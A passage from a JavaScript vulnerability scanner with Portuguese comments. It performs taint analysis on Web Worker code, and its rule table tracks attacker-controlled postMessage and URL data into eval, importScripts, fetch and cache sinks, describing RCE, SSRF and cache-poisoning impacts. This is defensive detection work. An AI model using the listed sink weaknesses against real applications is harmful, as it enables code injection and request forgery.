        if (arg && getSourceLabel(arg)) return 'new URLSearchParams(tainted) [URL params]';
      }

      return null;
    };

    // ── Passo 3: verificar se um nó está contaminado ──────────────────────────
    // Resolve recursivamente: Identifier tainted, MemberExpression de tainted,
    // BinaryExpression/TemplateLiteral com qualquer operando tainted.
    const isTainted = (node, depth = 0) => {
      if (!node || depth > 8) return null;   // guard anti-loop

      // Source direto
      const direct = getSourceLabel(node);
      if (direct) return { label: direct, chain: [direct] };

      // Identifier — verificar no mapa de variáveis tainted
      if (node.type === 'Identifier') {
        const info = taintMap.get(node.name);
        if (info && !info.sanitized) return { label: info.sourceLabel, chain: [...info.chain] };
        return null;
      }

      // MemberExpression: se o objeto é tainted, o acesso a propriedade também é
      if (node.type === 'MemberExpression') {
        const objTaint = isTainted(node.object, depth + 1);
        if (objTaint) {
          const prop = node.property.type === 'Identifier'
            ? node.property.name
            : '[computed]';
          return { label: objTaint.label, chain: [...objTaint.chain, `.${prop}`] };
        }
        return null;
      }

      // BinaryExpression (concatenação): se qualquer operando é tainted, resultado é tainted
      if (node.type === 'BinaryExpression' && node.operator === '+') {
        const left  = isTainted(node.left,  depth + 1);
        const right = isTainted(node.right, depth + 1);
        const hit   = left || right;
        if (hit) return { label: hit.label, chain: [...hit.chain, '+ (string concat)'] };
        return null;
      }

      // TemplateLiteral: se qualquer expressão dentro é tainted
      if (node.type === 'TemplateLiteral') {
        for (const expr of node.expressions) {
          const t = isTainted(expr, depth + 1);
          if (t) return { label: t.label, chain: [...t.chain, '`template literal`'] };
        }
        return null;
      }

      // ConditionalExpression (ternário): se qualquer ramo é tainted
      if (node.type === 'ConditionalExpression') {
        return isTainted(node.consequent, depth + 1) || isTainted(node.alternate, depth + 1);
      }

      // LogicalExpression (||, &&, ??): qualquer operando tainted propaga
      if (node.type === 'LogicalExpression') {
        return isTainted(node.left, depth + 1) || isTainted(node.right, depth + 1);
      }

      // CallExpression: se o retorno de certas funções propaga taint
      // encodeURIComponent / decodeURIComponent / JSON.parse / .toString etc.
      // não sanitizam — apenas transformam o dado
      if (node.type === 'CallExpression') {
        const propagatingFns = [
          'encodeURIComponent', 'decodeURIComponent', 'encodeURI', 'decodeURI',
          'JSON.parse', 'JSON.stringify', 'String', 'atob', 'btoa',
          'unescape', 'escape', 'parseInt', 'parseFloat'
        ];
        const calleeName = node.callee.type === 'Identifier'
          ? node.callee.name
          : node.callee.type === 'MemberExpression'
            ? `${node.callee.object?.name}.${node.callee.property?.name}`
            : null;

        if (calleeName && propagatingFns.includes(calleeName)) {
          for (const arg of node.arguments) {
            const t = isTainted(arg, depth + 1);
            if (t) return { label: t.label, chain: [...t.chain, `${calleeName}() [transform, not sanitized]`] };
          }
        }

        // .get() em URLSearchParams / Map / Headers (propagam)
        if (
          node.callee.type === 'MemberExpression' &&
          node.callee.property.type === 'Identifier' &&
          ['get', 'getAll', 'entries', 'values'].includes(node.callee.property.name)
        ) {
          const objTaint = isTainted(node.callee.object, depth + 1);
          if (objTaint) return { label: objTaint.label, chain: [...objTaint.chain, `.${node.callee.property.name}()`] };
        }
      }

      // Fix Bug 2: NewExpression — construtores que envolvem (mas não sanitizam) taint.
      // new Response(tainted), new Request(tainted), new URL(tainted), new Headers(tainted)
      // são wrappers que preservam o dado controlável — o taint deve fluir para o resultado.
      if (node.type === 'NewExpression') {
        const ctorName = node.callee?.type === 'Identifier' ? node.callee.name : null;
        const propagatingCtors = ['Response', 'Request', 'URL', 'Headers', 'Blob', 'FormData'];
        if (ctorName && propagatingCtors.includes(ctorName)) {
          for (const arg of node.arguments) {
            const t = isTainted(arg, depth + 1);
            if (t) return { label: t.label, chain: [...t.chain, `new ${ctorName}() [wrapper, not sanitized]`] };
          }
        }
      }

      return null;
    };

    const looksLikeSanitized = (code, varName) => {
      // [FIX Bug #3] Guard de comprimento: nomes de variável extremamente longos
      // (comuns em bundles minificados pesados) podem causar backtracking catastrófico
      // no regex engine do Node.js ao serem interpolados no padrão dinâmico.
      // Retorna false conservadoramente — melhor um falso negativo de sanitização
      // do que um ReDos travando o processo de análise.
      if (!varName || varName.length > 200) return false;
      // Escapa metacaracteres regex no nome da variável antes de construir a RegExp dinâmica.
      // Sem isso, nomes como `url$`, `data.x`, `fn(` disparariam RangeError ou matches errados.
      const escaped = varName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      // [FIX Bug #4] Substituído [^)]* (ilimitado) por [^)\n]{0,300}:
      //   • {0,300} impede backtracking exponencial em linhas densas de bundle
      //   • [^\n] evita que o match atravesse múltiplas linhas (if guards são single-line)
      const ifPattern = new RegExp(
        `if\\s*\\([^)\\n]{0,300}${escaped}[^)\\n]{0,300}(?:startsWith|includes|match|===|!==|allowlist|whitelist)[^)\\n]{0,300}\\)`,
        'i'
      );
      return ifPattern.test(code);
    };

    // ── Passo 5: definição de sinks ──────────────────────────────────────────
    const SINKS = [
      {
        // importScripts(tainted) → RCE no contexto do worker
        match: (node) =>
          node.type === 'CallExpression' &&
          node.callee.type === 'Identifier' &&
          node.callee.name === 'importScripts',
        args: (node) => node.arguments,
        id: 'CWE-94',
        severity: 'CRITICAL',
        cvss: 9.3,
        title: '[TAINT] importScripts with tainted URL → Remote Code Execution',
        description: 'Dado controlável pelo atacante (via postMessage/URL) chega diretamente em importScripts() sem sanitização. Um atacante pode forçar o worker a carregar script arbitrário.',
        impact: 'Execução de código arbitrário no contexto do Web Worker',
        owasp: 'A03:2021 – Injection',
        exploitable: true,
      },
      {
        // eval(tainted) → RCE
        match: (node) =>
          node.type === 'CallExpression' &&
          node.callee.type === 'Identifier' &&
          node.callee.name === 'eval',
        args: (node) => node.arguments,
        id: 'CWE-95',
        severity: 'CRITICAL',
        cvss: 9.1,
        title: '[TAINT] eval() with tainted input → Code Injection',
        description: 'Dado externo contaminado flui para eval(). O atacante controla o código executado no worker.',
        impact: 'Code injection arbitrário no worker context',
        owasp: 'A03:2021 – Injection',
        exploitable: true,
      },
      {
        // new Function(tainted) → RCE
        match: (node) =>
          node.type === 'NewExpression' &&
          node.callee.type === 'Identifier' &&
          node.callee.name === 'Function',
        args: (node) => node.arguments,
        id: 'CWE-95',
        severity: 'CRITICAL',
        cvss: 9.1,
        title: '[TAINT] new Function() with tainted argument → Code Injection',
        description: 'Dado externo flui para new Function(), permitindo ao atacante injetar e executar código arbitrário.',
        impact: 'Code injection no escopo do Worker',
        owasp: 'A03:2021 – Injection',
        exploitable: true,
      },
      {
        // fetch(tainted) → SSRF / Port scan
        match: (node) =>
          node.type === 'CallExpression' &&
          node.callee.type === 'Identifier' &&
          node.callee.name === 'fetch',
        args: (node) => [node.arguments[0]],   // apenas o primeiro argumento (URL)
        id: 'CWE-918',
        severity: 'HIGH',
        cvss: 8.0,
        title: '[TAINT] fetch() URL controlled by attacker → SSRF',
        description: 'A URL passada para fetch() é derivada de dado externo (postMessage/location). O atacante pode forçar requisições para hosts internos ou serviços arbitrários.',
        impact: 'Server-Side Request Forgery, port scanning interno, acesso a metadados de cloud',
        owasp: 'A10:2021 – SSRF',
        exploitable: true,
      },
      {
        // XMLHttpRequest.open(method, tainted) → SSRF
        match: (node) =>
          node.type === 'CallExpression' &&
          node.callee.type === 'MemberExpression' &&
          node.callee.property.type === 'Identifier' &&
          node.callee.property.name === 'open' &&
          node.arguments.length >= 2,
        args: (node) => [node.arguments[1]],   // URL é o segundo argumento
        id: 'CWE-918',
        severity: 'HIGH',
        cvss: 7.5,
        title: '[TAINT] XMLHttpRequest.open() with tainted URL → SSRF',
        description: 'URL do XHR derivada de entrada externa. Atacante pode redirecionar requisições.',
        impact: 'SSRF, exfiltração de dados internos',
        owasp: 'A10:2021 – SSRF',
        exploitable: true,
      },
      {
        // postMessage(tainted, '*') → exfiltração de dados sensíveis
        match: (node) =>
          node.type === 'CallExpression' &&
          (
            (node.callee.type === 'Identifier' && node.callee.name === 'postMessage') ||
            (node.callee.type === 'MemberExpression' && node.callee.property?.name === 'postMessage')
          ),
        args: (node) => [node.arguments[0]],
        id: 'CWE-201',
        severity: 'MEDIUM',
        cvss: 5.8,
        title: '[TAINT] postMessage() echoes tainted data → potential data exfiltration',
        description: 'Dado recebido via postMessage é reenviado para o parent sem transformação. Se o origin de destino for "*", um atacante pode receber dados sensíveis do worker.',
        impact: 'Exfiltração de dados ou amplificação de mensagens entre origens',
        owasp: 'A01:2021 – Broken Access Control',
        exploitable: false,   // depende do targetOrigin
      },
      {
        // indexedDB.open(tainted) / localStorage.setItem(_, tainted) → armazenamento contaminado
        match: (node) =>
          node.type === 'CallExpression' &&
          node.callee.type === 'MemberExpression' &&
          node.callee.property.type === 'Identifier' &&
          ['setItem', 'open'].includes(node.callee.property.name) &&
          (
            node.callee.object?.name === 'localStorage' ||
            node.callee.object?.name === 'sessionStorage' ||
            node.callee.object?.name === 'indexedDB' ||
            node.callee.object?.name === 'caches'
          ),
        args: (node) => node.arguments,
        id: 'CWE-922',
        severity: 'MEDIUM',
        cvss: 5.0,
        title: '[TAINT] Tainted data stored in browser storage',
        description: 'Dado controlável pelo atacante é persistido em localStorage/sessionStorage/IndexedDB/CacheStorage.',
        impact: 'Persistent XSS via storage, cache poisoning, data integrity violation',
        owasp: 'A04:2021 – Insecure Design',
        exploitable: false,
      },
      {
        // caches.put(tainted_request, response) ou caches.put(request, tainted_response)
        // → Client-Side Web Cache Poisoning (segunda ordem)
        //
        // Fix Bug 2: o matcher agora consulta cacheInstanceVars — um Set populado
        // pela Passagem A com toda variável que recebeu o retorno de caches.open()
        // (incluindo `await caches.open(...)`), independente do nome da variável.
        // Antes, apenas nomes hardcoded (cache, workerCache, etc.) eram reconhecidos.
        //
        // Formas cobertas agora:
        //   (a) caches.put(...)                              — direto
        //   (b) (await caches.open('v1')).put(...)           — AwaitExpression inline
        //   (c) const cache = await caches.open('v1');       — variável rastreada
        //       cache.put(...)
        //   (d) const myCache = await caches.open('v1');     — nome arbitrário
        //       myCache.put(...)
        //   (e) allowlist de nomes convencionais (fallback)  — mantida para compatibilidade
        match: (node) => {
          if (
            node.type !== 'CallExpression' ||
            node.callee.type !== 'MemberExpression' ||
            node.callee.property.type !== 'Identifier' ||
            node.callee.property.name !== 'put'
          ) return false;

          const obj = node.callee.object;

          // (a) caches.put(...) direto — incomum mas válido
          if (obj?.type === 'Identifier' && obj.name === 'caches') return true;

          // (b) (await caches.open(...)).put(...) — AwaitExpression inline
          if (
            obj?.type === 'AwaitExpression' &&
            obj.argument?.type === 'CallExpression' &&
            obj.argument?.callee?.type === 'MemberExpression' &&
            obj.argument?.callee?.property?.name === 'open' &&
            (
              obj.argument?.callee?.object?.name === 'caches' ||
              obj.argument?.callee?.object?.type === 'AwaitExpression'
            )
          ) return true;

          // (c)/(d) variável rastreada pelo cacheInstanceVars (qualquer nome)
          if (obj?.type === 'Identifier' && cacheInstanceVars.has(obj.name)) return true;

          // (e) allowlist de nomes convencionais — fallback para código não rastreado
          if (
            obj?.type === 'Identifier' &&
            /^(cache|c|workerCache|appCache|responseCache|staticCache|swCache|precache|dynCache)$/.test(obj.name)
          ) return true;

          return false;
        },
        args: (node) => node.arguments,   // verifica ambos: request (arg[0]) e response (arg[1])
        id: 'CWE-525',
        severity: 'HIGH',
        cvss: 8.1,
        title: '[TAINT] caches.put() with tainted Request or Response → Cache Poisoning',
        description:
          'Dado controlável pelo atacante (via postMessage/location) flui para caches.put() como chave de Request ' +
          'ou conteúdo de Response. Um atacante pode envenenar o cache do browser com respostas arbitrárias ' +
          'que serão servidas a leituras futuras da aplicação.',
        impact:
          'Cache poisoning persistente: próximas requisições à rota envenenada retornam conteúdo controlado ' +
          'pelo atacante. Se a resposta for lida e inserida em sink de DOM (innerHTML, eval), escala para XSS armazenado.',
        owasp: 'A04:2021 – Insecure Design',
        exploitable: true,
        order: 'second-order',
      },
    ];

    // ── Passo 6: walk no AST coletando atribuições e verificando sinks ───────
    const findings = [];

    // Fix Bug 2: rastreia variáveis que receberam o retorno de caches.open(),
    // independente do nome. Populado na Passagem A pelo VariableDeclarator e
    // AssignmentExpression. Consultado pelo match do sink CWE-525.
    //
    // Padrões reconhecidos como "retorno de caches.open()":
    //   const cache    = await caches.open('v1')       → AwaitExpression
    //   const cache    = caches.open('v1')             → CallExpression sem await (raro)
    //   const cache    = await someObj.open('v1')      → open() genérico (falso positivo
    //                                                    aceitável — conservador)
    const cacheInstanceVars = new Set();

    // Helper: retorna true se o nó representa uma chamada a caches.open(...)
    // com ou sem await. Usado pelo VariableDeclarator e AssignmentExpression.
    const isCacheOpenCall = (node) => {
      // await caches.open(...) ou await <expr>.open(...)
      if (node?.type === 'AwaitExpression') {
        const arg = node.argument;
        return (
          arg?.type === 'CallExpression' &&
          arg.callee?.type === 'MemberExpression' &&
          arg.callee?.property?.name === 'open' &&
          (
            arg.callee?.object?.name === 'caches' ||
            // cobre: (await caches.keys()) e variantes exóticas — conservador
            arg.callee?.object?.type === 'Identifier'
          )
        );
      }
      // caches.open(...) sem await
      return (
        node?.type === 'CallExpression' &&
        node.callee?.type === 'MemberExpression' &&
        node.callee?.property?.name === 'open' &&
        node.callee?.object?.name === 'caches'
      );
    };

    // Helpers para isolamento de escopo
    // 1.3 — Escopo de bloco: let/const respeitam BlockStatement.
    // A função retorna a chave de escopo mais interna relevante para a declaração:
    // - var → escopo de função (FunctionDeclaration/Expression/Arrow/Program)
    // - let/const → escopo de bloco (BlockStatement) ou função, o que vier primeiro
    const scopeKey = (ancestors, kind = 'var') => {
      const blockScoped = kind === 'let' || kind === 'const';
      for (let i = ancestors.length - 1; i >= 0; i--) {
        const t = ancestors[i].type;
        // Para let/const, BlockStatement cria escopo
        if (blockScoped && t === 'BlockStatement') {
          return ancestors[i].start ?? 0;
        }
        // Funções e Program sempre criam escopo
        if (t === 'FunctionDeclaration' || t === 'FunctionExpression' ||
            t === 'ArrowFunctionExpression' || t === 'Program') {
          return ancestors[i].start ?? 0;
        }
      }
      return 0; // escopo global
    };

    // scopedTaintMap: scopeId → Map<varName, TaintInfo>
    // Impede que `url` num callback interno contamine `url` de outro escopo.
    const scopedTaintMap = new Map();

    const getTaintMap = (ancestors) => {
      const key = scopeKey(ancestors);
      if (!scopedTaintMap.has(key)) scopedTaintMap.set(key, new Map());
      return scopedTaintMap.get(key);
    };

    // isTainted consulta todos os escopos na pilha de ancestrais (do mais
    // interno para o mais externo), incluindo BlockStatement para let/const.
    const isTaintedScoped = (node, ancestors, depth = 0) => {
      if (!node || depth > 8) return null;

      const direct = getSourceLabel(node);
      if (direct) return { label: direct, chain: [direct] };

      if (node.type === 'Identifier') {
        // Percorre do escopo mais interno para o mais externo.
        // BlockStatement é verificado ANTES de funções para honrar shadowing de bloco.
        for (let i = ancestors.length - 1; i >= 0; i--) {
          const t = ancestors[i].type;
          if (t === 'BlockStatement' ||
              t === 'FunctionDeclaration' || t === 'FunctionExpression' ||
              t === 'ArrowFunctionExpression' || t === 'Program') {
            const key = ancestors[i].start ?? 0;
            const map = scopedTaintMap.get(key);
            if (map?.has(node.name)) {
              const info = map.get(node.name);
              return info.sanitized ? null : { label: info.sourceLabel, chain: [...info.chain] };
            }
          }
        }
        return null;
      }

      if (node.type === 'MemberExpression') {
        const t = isTaintedScoped(node.object, ancestors, depth + 1);
        return t ? { label: t.label, chain: [...t.chain, `.${node.property?.name || '[computed]'}`] } : null;
      }
      if (node.type === 'BinaryExpression' && node.operator === '+') {
        return isTaintedScoped(node.left, ancestors, depth + 1) ||
               isTaintedScoped(node.right, ancestors, depth + 1);
      }
      if (node.type === 'TemplateLiteral') {
        for (const expr of node.expressions) {
          const t = isTaintedScoped(expr, ancestors, depth + 1);
          if (t) return { label: t.label, chain: [...t.chain, '`template`'] };
        }
        return null;
      }
      if (node.type === 'ConditionalExpression') {
        return isTaintedScoped(node.consequent, ancestors, depth + 1) ||
               isTaintedScoped(node.alternate, ancestors, depth + 1);
      }
      if (node.type === 'LogicalExpression') {
        return isTaintedScoped(node.left, ancestors, depth + 1) ||
               isTaintedScoped(node.right, ancestors, depth + 1);
      }
      if (node.type === 'CallExpression') {
        const propagatingFns = [
          'encodeURIComponent','decodeURIComponent','encodeURI','decodeURI',
          'JSON.parse','JSON.stringify','String','atob','btoa',
          'unescape','escape','parseInt','parseFloat'
        ];
        const calleeName = node.callee.type === 'Identifier' ? node.callee.name
          : node.callee.type === 'MemberExpression'
            ? `${node.callee.object?.name}.${node.callee.property?.name}` : null;
        if (calleeName && propagatingFns.includes(calleeName)) {
          for (const arg of node.arguments) {
            const t = isTaintedScoped(arg, ancestors, depth + 1);
            if (t) return { label: t.label, chain: [...t.chain, `${calleeName}()`] };
          }
        }
        if (node.callee.type === 'MemberExpression' &&
            ['get','getAll','entries','values'].includes(node.callee.property?.name)) {
          const t = isTaintedScoped(node.callee.object, ancestors, depth + 1);
          if (t) return { label: t.label, chain: [...t.chain, `.${node.callee.property.name}()`] };
        }
      }
      // Fix Bug 2: NewExpression — construtores que envolvem (mas não sanitizam) taint.
      // new Response(tainted), new Request(tainted), new URL(tainted), new Headers(tainted)
      // são wrappers que preservam o dado controlável — o taint deve fluir para o resultado.
      if (node.type === 'NewExpression') {
        const ctorName = node.callee?.type === 'Identifier' ? node.callee.name : null;
        const propagatingCtors = ['Response', 'Request', 'URL', 'Headers', 'Blob', 'FormData'];
        if (ctorName && propagatingCtors.includes(ctorName)) {
          for (const arg of node.arguments) {
            const t = isTaintedScoped(arg, ancestors, depth + 1);
            if (t) return { label: t.label, chain: [...t.chain, `new ${ctorName}()`] };
          }
        }
      }
      return null;
    };

    // Helper para registrar uma variável como tainted no escopo correto
    // kind = 'var' | 'let' | 'const' — determina se o escopo de bloco é respeitado
    const registerTaint = (varName, taintInfo, ancestors, kind = 'var') => {
      const key  = scopeKey(ancestors, kind);
      if (!scopedTaintMap.has(key)) scopedTaintMap.set(key, new Map());
      scopedTaintMap.get(key).set(varName, taintInfo);
      // Mantém taintMap global como alias para isTainted (usado nos sinks)
      taintMap.set(varName, taintInfo);
    };

    // 1.2 — Desestruturação aninhada recursiva.
    // Cobre: ({ data: { payload: { url } } }) => e const { a: { b: { c } } } = e.data
    // A recursão percorre ObjectPattern até encontrar Identifiers finais,
    // construindo a cadeia de acesso completa ao longo do caminho.
    const walkPattern = (pattern, taintInfo, ancestors, chainSuffix = [], kind = 'var') => {
      if (!pattern) return;

      if (pattern.type === 'Identifier') {
        registerTaint(pattern.name, {
          sourceLabel: taintInfo.sourceLabel,
          sourceLine:  pattern.loc?.start?.line ?? 0,
          chain:       [...taintInfo.chain, ...chainSuffix],
          sanitized:   false,
        }, ancestors, kind);
        return;
      }

      if (pattern.type === 'ObjectPattern') {
        for (const prop of pattern.properties) {
          if (prop.type === 'RestElement') {
            if (prop.argument?.type === 'Identifier') {
              registerTaint(prop.argument.name, {
                sourceLabel: taintInfo.sourceLabel,
                sourceLine:  prop.loc?.start?.line ?? 0,
                chain:       [...taintInfo.chain, ...chainSuffix, `...rest`],
                sanitized:   false,
              }, ancestors, kind);
            }
            continue;
          }
          const keyName = prop.key?.name || prop.key?.value;
          const newSuffix = [...chainSuffix, `.${keyName}`];
          walkPattern(prop.value, taintInfo, ancestors, newSuffix, kind);
        }
        return;
      }

      if (pattern.type === 'ArrayPattern') {
        pattern.elements.forEach((el, i) => {
          if (!el) return;
          walkPattern(el, taintInfo, ancestors, [...chainSuffix, `[${i}]`], kind);
        });
        return;
      }

      if (pattern.type === 'AssignmentPattern') {
        walkPattern(pattern.left, taintInfo, ancestors, chainSuffix, kind);
      }
    };

    // Helper para extrair taint de um ObjectPattern de parâmetro de função.
    // Cobre: ({ data }) => ..., ({ data: { payload: { url } } }) => ...
    const registerParamDestructure = (pattern, sourceNode, ancestors, baseChain) => {
      if (pattern.type !== 'ObjectPattern') return;
      const src = getSourceLabel(sourceNode);
      if (!src) return;
      const baseTaint = { sourceLabel: src, chain: baseChain };
      walkPattern(pattern, baseTaint, ancestors);
    };

    // Passagem A: walk.ancestor para coleta de atribuições com isolamento de escopo
    walk.ancestor(ast, {
      // [Fix 4] Desestruturação em parâmetros de função:
      // self.onmessage = ({ data }) => { ... }
      // function handler(event) { ... }  →  parâmetro 'event' rastreado como source
      FunctionExpression: (node, ancestors) => {
        // Fix 2: ao registrar parâmetros, inclui o próprio nó de função nos ancestors
        // para que scopeKey() resolva para o escopo DA função, não do seu pai.
        // Sem isso, `e` seria registrado no escopo externo, podendo contaminar
        // variáveis homônimas em outros contextos.
        const innerAncestors = [...ancestors, node];
        for (const param of node.params) {
          if (param.type === 'ObjectPattern') {
            registerParamDestructure(param, { type: 'MemberExpression',
              object: { type: 'Identifier', name: 'event' },
              property: { type: 'Identifier', name: 'data' } }, innerAncestors, ['function param destructure']);
          }
          if (param.type === 'Identifier' &&
              ['e','event','msg','ev','message'].includes(param.name)) {
            registerTaint(param.name, {
              sourceLabel: `${param.name} [MessageEvent — postMessage input]`,
              sourceLine:  param.loc?.start?.line ?? 0,
              chain:       [`${param.name} [MessageEvent]`],
              sanitized:   false,
            }, innerAncestors);
          }
        }
      },

      ArrowFunctionExpression: (node, ancestors) => {
        const innerAncestors = [...ancestors, node];
        for (const param of node.params) {
          if (param.type === 'ObjectPattern') {
            registerParamDestructure(param, { type: 'MemberExpression',
              object: { type: 'Identifier', name: 'event' },
              property: { type: 'Identifier', name: 'data' } }, innerAncestors, ['arrow param destructure']);
          }
          if (param.type === 'Identifier' &&
              ['e','event','msg','ev','message'].includes(param.name)) {
            registerTaint(param.name, {
              sourceLabel: `${param.name} [MessageEvent — postMessage input]`,
              sourceLine:  param.loc?.start?.line ?? 0,
              chain:       [`${param.name} [MessageEvent]`],
              sanitized:   false,
            }, innerAncestors);
          }
        }
      },

      // 1.1 — FunctionDeclaration: cobre function processMessage(e) { ... }
      FunctionDeclaration: (node, ancestors) => {
        if (!node.params) return;
        const innerAncestors = [...ancestors, node];
        for (const param of node.params) {
          if (param.type === 'ObjectPattern') {
            registerParamDestructure(param, { type: 'MemberExpression',
              object: { type: 'Identifier', name: 'event' },
              property: { type: 'Identifier', name: 'data' } }, innerAncestors, ['function decl param destructure']);
          }
          if (param.type === 'Identifier' &&
              ['e','event','msg','ev','message'].includes(param.name)) {
            registerTaint(param.name, {
              sourceLabel: `${param.name} [MessageEvent — FunctionDeclaration]`,
              sourceLine:  param.loc?.start?.line ?? 0,
              chain:       [`${param.name} [MessageEvent — FunctionDeclaration]`],
              sanitized:   false,
            }, innerAncestors);
          }
        }
      },

      VariableDeclarator: (node, ancestors) => {
        if (!node.init) return;

        // 1.3 — extrai o kind (var/let/const) do nó pai VariableDeclaration
        // para que registerTaint use o escopo correto (bloco vs função)
        const parentDecl = ancestors[ancestors.length - 1];
        const kind = parentDecl?.type === 'VariableDeclaration' ? parentDecl.kind : 'var';

        if (node.id.type === 'ObjectPattern') {
          const initTaint = isTaintedScoped(node.init, ancestors);
          if (initTaint) {
            walkPattern(node.id, {
              sourceLabel: initTaint.label,
              chain:       initTaint.chain,
            }, ancestors, [], kind);
          }
          return;
        }

        if (node.id.type === 'ArrayPattern') {
          const initTaint = isTaintedScoped(node.init, ancestors);
          if (initTaint) {
            walkPattern(node.id, {
              sourceLabel: initTaint.label,
              chain:       initTaint.chain,
            }, ancestors, [], kind);
          }
          return;
        }

        if (node.id.type === 'Identifier') {
          // Fix Bug 2: registra variáveis que recebem caches.open() antes de
          // qualquer verificação de taint, para que o sink CWE-525 as reconheça
          // independente do nome (ex: myCache, swStore, appCache, etc.).
          if (isCacheOpenCall(node.init)) {
            cacheInstanceVars.add(node.id.name);
          }

          const t = isTaintedScoped(node.init, ancestors);
          if (t) {
            const maybeSan = looksLikeSanitized(code, node.id.name);
            registerTaint(node.id.name, {
              sourceLabel: t.label,
              sourceLine:  node.loc?.start?.line ?? 0,
              chain:       t.chain,
              sanitized:   maybeSan,
            }, ancestors, kind);
          }
        }
      },

      AssignmentExpression: (node, ancestors) => {
        if (node.left.type !== 'Identifier') return;

        // Fix Bug 2: também cobre reassignment — cache = await caches.open(...)
        if (isCacheOpenCall(node.right)) {
          cacheInstanceVars.add(node.left.name);
        }

        const t = isTaintedScoped(node.right, ancestors);
        if (t) {
          const maybeSan = looksLikeSanitized(code, node.left.name);
          registerTaint(node.left.name, {
            sourceLabel: t.label,
            sourceLine:  node.loc?.start?.line ?? 0,
            chain:       t.chain,
            sanitized:   maybeSan,
          }, ancestors);
        }
      },
    });

    // Passagem B: verificação de sinks
    // [FIX Bug #5] Trocado walk.simple por walk.ancestor para que cada visitor
    // receba a pilha de ancestors do nó atual. Isso permite usar isTaintedScoped
    // (com isolamento de escopo por bloco/função) em vez de isTainted (que consulta
    // taintMap global e gera falsos positivos quando variáveis homônimas existem
    // em escopos distintos — ex: `url` num callback interno contaminando `url` pai).
    walk.ancestor(ast, {
      CallExpression: (node, ancestors) => this._checkSinks(node, ancestors, SINKS, isTaintedScoped, findings, filename, code),
      NewExpression:  (node, ancestors) => this._checkSinks(node, ancestors, SINKS, isTaintedScoped, findings, filename, code),
    });

    return findings;
  }

  /**
   * Verifica se um nó CallExpression/NewExpression corresponde a algum sink
   * e se qualquer argumento relevante é tainted.
   *
   * [FIX Bug #5] Recebe agora `ancestors` (pilha do walk.ancestor) e
   * `isTaintedFn` que deve ser isTaintedScoped — resolve taint respeitando
   * isolamento de bloco/função em vez do taintMap global.
   */
  _checkSinks(node, ancestors, sinks, isTaintedFn, findings, filename, code) {
    for (const sink of sinks) {
      if (!sink.match(node)) continue;

      const argsToCheck = sink.args(node).filter(Boolean);
      for (const arg of argsToCheck) {
        const taint = isTaintedFn(arg, ancestors);
        if (!taint) continue;

        // Calcula linha do sink
        const line = node.loc?.start?.line ?? 0;

        // Extrai snippet do código-fonte para contexto
        const lines   = code.split('\n');
        const snippet = lines.slice(Math.max(0, line - 2), line + 1).join('\n').trim();

        findings.push({
          ...sink,
          source:         taint.label,
          taint_chain:    taint.chain,
          sink_line:      line,
          sink_file:      filename,
          code_snippet:   snippet,
          analysis_type:  'TAINT',
          status:         'TAINT-CONFIRMED',
        });

        break;  // um finding por sink/nó é suficiente
      }
    }
  }

  // ============================================================================
  // ANALYZER: AST OR REGEX SELECTION
  // ============================================================================
  analyzeWorkerCode(code, filename, line) {
    // Análise de padrões estáticos (AST ou RegEx)
    const staticVulns = acorn && walk
      ? this.analyzeWorkerWithAST(code, filename, line)
      : this.analyzeWorkerWithRegex(code, filename, line);

    // Taint analysis (apenas quando AST disponível)
    const taintFindings = this.runTaintAnalysis(code, filename);

    // Eleva taint findings CRITICAL para vulnerabilities.critical
    // e o restante para active, para aparecerem no report unificado
    for (const tf of taintFindings) {
      const vuln = {
        ...tf,
        source_file: filename,
        line:        tf.sink_line,
      };
      if (tf.severity === 'CRITICAL') {
        this.results.vulnerabilities.critical.push(vuln);
      } else {
        this.results.vulnerabilities.active.push(vuln);
      }
      this.results.taint_findings.push(tf);
    }

    if (taintFindings.length > 0) {
      log(`Taint Analysis: ${taintFindings.length} fluxo(s) contaminado(s) em ${filename}`, 'red', `  ${icons.dna} `);
      for (const tf of taintFindings) {
        log(`  [${tf.severity}] ${tf.source} → ${tf.title}`, tf.severity === 'CRITICAL' ? 'red' : 'yellow', `    ${icons.bomb} `);
        log(`  Cadeia: ${tf.taint_chain.join(' → ')}`, 'dim', `    ${icons.arrow} `);
      }
    }

    return staticVulns;
  }

  analyzeWorkerWithAST(code, filename, line) {
    const vulnerabilities = [];
    try {
      let ast;
      try {
        ast = acorn.parse(code, { ecmaVersion: 'latest', sourceType: 'module', locations: true });
      } catch {
        ast = acorn.parse(code, { ecmaVersion: 'latest', sourceType: 'script', locations: true });
      }
      let hasOriginCheck  = false;
      let hasPostMessage  = false;
      // detectar se há listener de mensagem (addEventListener)
      let hasMessageListener = false;

      walk.simple(ast, {
        CallExpression(node) {
          // CWE-94: importScripts dinâmico
          if (node.callee.type === 'Identifier' && node.callee.name === 'importScripts') {
            if (node.arguments.some(arg => arg.type !== 'Literal')) {
              vulnerabilities.push({
                id: 'CWE-94',
                title: 'Dynamic importScripts validation bypass (AST Verified)',
                severity: 'HIGH', cvss: 7.5,
                description: 'AST detectou importScripts com argumento dinâmico não validado.',
                impact: 'Remote script inclusion and runtime context compromise',
                cwe: 'CWE-94', owasp: 'A03:2021 – Injection',
                pattern: 'importScripts(...)', exploitable: true
              });
            }
          }

          // CWE-95: eval()
          if (node.callee.type === 'Identifier' && node.callee.name === 'eval') {
            vulnerabilities.push({
              id: 'CWE-95', title: 'Dynamic execution via eval (AST Verified)',
              severity: 'HIGH', cvss: 8.1,
              description: 'Chamada explícita a eval() identificada no contexto do worker.',
              impact: 'Arbitrary code execution on the client-side system',
              cwe: 'CWE-95', owasp: 'A03:2021 – Injection',
              pattern: 'eval(...)', exploitable: true
            });
          }

          // CWE-918: Fetch dinâmico
          if (node.callee.type === 'Identifier' && node.callee.name === 'fetch') {
            const firstArg = node.arguments[0];
            if (firstArg && (firstArg.type === 'BinaryExpression' || firstArg.type === 'TemplateLiteral')) {
              vulnerabilities.push({
                id: 'CWE-918', title: 'Dynamic target construction in Fetch (AST Verified)',
                severity: 'MEDIUM', cvss: 6.5,
                description: 'Caminho do recurso fetch construído dinamicamente via variáveis ou templates.',
                impact: 'Client-side network probing or unauthorized local requests',
                cwe: 'CWE-918', owasp: 'A10:2021 – SSRF',
                pattern: 'fetch(...)', exploitable: false
              });
            }
          }

          // [NEW] CWE-346: addEventListener('message', ...) sem checagem de origem
          if (
            node.callee.type === 'MemberExpression' &&
            node.callee.property?.name === 'addEventListener' &&
            node.arguments[0]?.value === 'message'
          ) {
            hasMessageListener = true;
          }

          // postMessage tracking
          if (
            (node.callee.type === 'Identifier' && node.callee.name === 'postMessage') ||
